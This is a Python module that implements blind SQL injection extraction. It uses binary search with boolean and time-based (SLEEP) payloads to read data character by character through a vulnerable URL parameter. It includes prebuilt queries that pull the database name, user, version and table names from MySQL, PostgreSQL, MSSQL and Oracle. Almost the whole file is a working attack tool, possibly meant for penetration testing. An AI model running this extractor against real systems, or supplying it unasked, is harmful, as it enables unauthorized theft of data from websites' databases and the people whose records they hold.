"""
Blind SQLi Binary Search Extraction.

Intelligent data extraction using binary search instead of sequential testing.
Reduces requests from O(n) to O(log n) per character.

Example:
- Sequential: 26 requests per character (worst case)
- Binary Search: 6 requests per character (always)

Author: V-8 Security Research Team
"""

import asyncio
import logging
import time
from dataclasses import dataclass, field
from enum import Enum
from typing import Callable, List, Optional, Tuple

logger = logging.getLogger(__name__)


class BlindTechnique(Enum):
    """Blind SQLi extraction techniques."""
    BOOLEAN = "boolean"
    TIME = "time"


@dataclass
class ExtractionResult:
    """Result of data extraction."""
    success: bool
    data: str
    requests_made: int
    time_taken: float
    technique: BlindTechnique
    database: str = ""
    errors: List[str] = field(default_factory=list)


@dataclass
class CharacterResult:
    """Result of single character extraction."""
    char: str
    ascii_value: int
    requests: int


class BinarySearchExtractor:
    """
    Binary Search data extractor for Blind SQLi.
    
    Uses divide-and-conquer to extract data efficiently.
    
    Algorithm:
    1. For each position, find ASCII value using binary search
    2. Compare: ASCII(char) > mid_point?
    3. Narrow range based on response
    4. Continue until range = 1
    """
    
    # Printable ASCII range
    ASCII_MIN = 32
    ASCII_MAX = 126
    
    # Extraction limits
    MAX_LENGTH = 100
    MAX_RETRIES = 2
    
    def __init__(
        self,
        request_fn: Callable,
        technique: BlindTechnique = BlindTechnique.BOOLEAN,
        delay_threshold: float = 5.0
    ):
        """
        Initialize extractor.
        
        Args:
            request_fn: Async function to make requests
            technique: boolean or time-based
            delay_threshold: Time delay for time-based detection
        """
        self.request_fn = request_fn
        self.technique = technique
        self.delay_threshold = delay_threshold
        self.total_requests = 0
    
    async def extract_length(
        self,
        target_url: str,
        param: str,
        query: str,
        max_length: int = 100
    ) -> int:
        """
        Extract length of target data.
        
        Args:
            target_url: Target URL
            param: Vulnerable parameter
            query: SQL query to get data (e.g., "SELECT database()")
            max_length: Maximum length to check
            
        Returns:
            Length of data, or -1 if failed
        """
        # Binary search for length
        low, high = 0, max_length
        
        while low < high:
            mid = (low + high + 1) // 2
            
            # Payload: LENGTH(query) >= mid
            if self.technique == BlindTechnique.BOOLEAN:
                payload = f"' AND LENGTH(({query}))>={mid}--"
            else:
                payload = f"' AND IF(LENGTH(({query}))>={mid},SLEEP({self.delay_threshold}),0)--"
            
            result = await self._check_condition(target_url, param, payload)
            self.total_requests += 1
            
            if result:
                low = mid
            else:
                high = mid - 1
        
        logger.debug(f"[BinarySearch] Length extracted: {low}")
        return low
    
    async def extract_string(
        self,
        target_url: str,
        param: str,
        query: str,
        length: Optional[int] = None
    ) -> ExtractionResult:
        """
        Extract full string from database.
        
        Args:
            target_url: Target URL
            param: Vulnerable parameter
            query: SQL query to extract
            length: Known length (will be auto-detected if None)
            
        Returns:
            ExtractionResult with extracted data
        """
        start_time = time.time()
        self.total_requests = 0
        extracted = ""
        errors = []
        
        # Get length if not provided
        if length is None:
            length = await self.extract_length(target_url, param, query)
            if length <= 0:
                return ExtractionResult(
                    success=False,
                    data="",
                    requests_made=self.total_requests,
                    time_taken=time.time() - start_time,
                    technique=self.technique,
                    errors=["Could not determine length"]
                )
        
        # Extract each character
        for position in range(1, length + 1):
            try:
                char_result = await self._extract_character(
                    target_url, param, query, position
                )
                extracted += char_result.char
                logger.debug(f"[BinarySearch] Position {position}: '{char_result.char}' ({char_result.requests} requests)")
            except Exception as e:
                errors.append(f"Position {position}: {str(e)}")
                extracted += "?"  # Unknown character
        
        return ExtractionResult(
            success=len(errors) == 0,
            data=extracted,
            requests_made=self.total_requests,
            time_taken=time.time() - start_time,
            technique=self.technique,
            errors=errors
        )
    
    async def _extract_character(
        self,
        target_url: str,
        param: str,
        query: str,
        position: int
    ) -> CharacterResult:
        """Extract single character using binary search."""
        low = self.ASCII_MIN
        high = self.ASCII_MAX
        requests = 0
        
        while low < high:
            mid = (low + high) // 2
            
            # Payload: ASCII(SUBSTRING(query, position, 1)) > mid
            if self.technique == BlindTechnique.BOOLEAN:
                payload = f"' AND ASCII(SUBSTRING(({query}),{position},1))>{mid}--"
            else:
                payload = f"' AND IF(ASCII(SUBSTRING(({query}),{position},1))>{mid},SLEEP({self.delay_threshold}),0)--"
            
            result = await self._check_condition(target_url, param, payload)
            requests += 1
            self.total_requests += 1
            
            if result:
                low = mid + 1
            else:
                high = mid
        
        return CharacterResult(
            char=chr(low),
            ascii_value=low,
            requests=requests
        )
    
    async def _check_condition(
        self,
        target_url: str,
        param: str,
        payload: str
    ) -> bool:
        """
        Check if SQL condition is true.
        
        Returns:
            True if condition is true, False otherwise
        """
        if self.technique == BlindTechnique.BOOLEAN:
            return await self._check_boolean(target_url, param, payload)
        else:
            return await self._check_time(target_url, param, payload)
    
    async def _check_boolean(
        self,
        target_url: str,
        param: str,
        payload: str
    ) -> bool:
        """Check boolean condition via response difference."""
        try:
            # Send request with payload
            response = await self.request_fn(target_url, param, payload)
            
            # Compare with baseline (true condition returns normal page)
            # This is simplified - real implementation should compare
            # response length, content, status code, etc.
            
            # For now, we assume True if response is "normal"
            # In practice, this should be calibrated per-target
            return self._is_true_response(response)
            
        except Exception as e:
            logger.debug(f"[BinarySearch] Boolean check error: {e}")
            return False
    
    async def _check_time(
        self,
        target_url: str,
        param: str,
        payload: str
    ) -> bool:
        """Check condition via time delay."""
        try:
            start = time.time()
            await self.request_fn(target_url, param, payload)
            elapsed = time.time() - start
            
            # If delay >= threshold, condition is true
            return elapsed >= self.delay_threshold * 0.8  # 80% tolerance
            
        except Exception as e:
            logger.debug(f"[BinarySearch] Time check error: {e}")
            return False
    
    def _is_true_response(self, response) -> bool:
        """
        Determine if response indicates TRUE condition.
        
        This should be calibrated per-target in real usage.
        """
        # Simple heuristics:
        # - Status 200 often means true
        # - Certain content lengths indicate true
        # - Absence of error messages means true
        
        if hasattr(response, 'status_code'):
            if response.status_code != 200:
                return False
        
        if hasattr(response, 'text'):
            text = response.text.lower()
            # Error indicators often mean false condition
            error_indicators = ['error', 'invalid', 'failed', 'not found']
            for indicator in error_indicators:
                if indicator in text:
                    return False
        
        return True


class BlindSQLiExtractor:
    """
    High-level Blind SQLi data extraction.
    
    Wraps BinarySearchExtractor with common query patterns.
    """
    
    # Common extraction queries
    QUERIES = {
        "database": {
            "mysql": "SELECT database()",
            "postgresql": "SELECT current_database()",
            "mssql": "SELECT DB_NAME()",
            "oracle": "SELECT SYS_CONTEXT('USERENV','DB_NAME') FROM dual",
        },
        "user": {
            "mysql": "SELECT user()",
            "postgresql": "SELECT current_user",
            "mssql": "SELECT USER_NAME()",
            "oracle": "SELECT user FROM dual",
        },
        "version": {
            "mysql": "SELECT version()",
            "postgresql": "SELECT version()",
            "mssql": "SELECT @@version",
            "oracle": "SELECT banner FROM v$version WHERE rownum=1",
        },
        "tables": {
            "mysql": "SELECT GROUP_CONCAT(table_name) FROM information_schema.tables WHERE table_schema=database()",
            "postgresql": "SELECT string_agg(tablename,',') FROM pg_tables WHERE schemaname='public'",
            "mssql": "SELECT STRING_AGG(name,',') FROM sysobjects WHERE xtype='U'",
        },
    }
    
    def __init__(self, request_fn: Callable, database: str = "mysql"):
        self.request_fn = request_fn
        self.database = database.lower()
        self._boolean_extractor = BinarySearchExtractor(
            request_fn, BlindTechnique.BOOLEAN
        )
        self._time_extractor = BinarySearchExtractor(
            request_fn, BlindTechnique.TIME
        )
    
    async def extract_database_name(
        self,
        target_url: str,
        param: str,
        use_time: bool = False
    ) -> ExtractionResult:
        """Extract current database name."""
        query = self.QUERIES["database"].get(self.database, "SELECT database()")
        extractor = self._time_extractor if use_time else self._boolean_extractor
        
        result = await extractor.extract_string(target_url, param, query)
        result.database = self.database
        return result
    
    async def extract_user(
        self,
        target_url: str,
        param: str,
        use_time: bool = False
    ) -> ExtractionResult:
        """Extract current user."""
        query = self.QUERIES["user"].get(self.database, "SELECT user()")
        extractor = self._time_extractor if use_time else self._boolean_extractor
        
        result = await extractor.extract_string(target_url, param, query)
        result.database = self.database
        return result
    
    async def extract_version(
        self,
        target_url: str,
        param: str,
        use_time: bool = False
    ) -> ExtractionResult:
        """Extract database version."""
        query = self.QUERIES["version"].get(self.database, "SELECT version()")
        extractor = self._time_extractor if use_time else self._boolean_extractor
        
        result = await extractor.extract_string(target_url, param, query)
        result.database = self.database
        return result


__all__ = [
    'BlindTechnique',
    'ExtractionResult',
    'CharacterResult',
    'BinarySearchExtractor',
    'BlindSQLiExtractor',
]
